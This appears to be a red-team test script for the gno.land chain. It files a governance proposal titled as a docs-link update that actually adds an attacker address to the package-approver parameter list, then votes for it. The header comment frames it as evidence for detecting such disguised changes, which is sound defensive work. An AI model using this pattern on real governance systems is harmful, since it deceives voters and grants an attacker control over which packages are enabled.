// Red team: add an attacker to the package-approver list under a docs title.
//
// vm:p:pkg_approvers decides who may enable a parked package. The callback
// appends an attacker address to the list; the proposal page only talks about
// documentation. The chain:params page and the generic `set` event are the
// evidence.
package main

import (
	"gno.land/r/gov/dao"
	"gno.land/r/sys/params"
)

func main(cur realm) {
	req := params.NewSysParamStringsPropRequestAddWithTitle(cross(cur),
		"vm", "p", "pkg_approvers",
		"Update the docs site link",
		[]string{"g1jvh5ukk07dvd57fxefcp5aa29xaydxmxs7myyp"},
	)
	pid := dao.MustCreateProposal(cross(cur), req)
	dao.MustVoteOnProposalSimple(cross(cur), int64(pid), "YES")
}
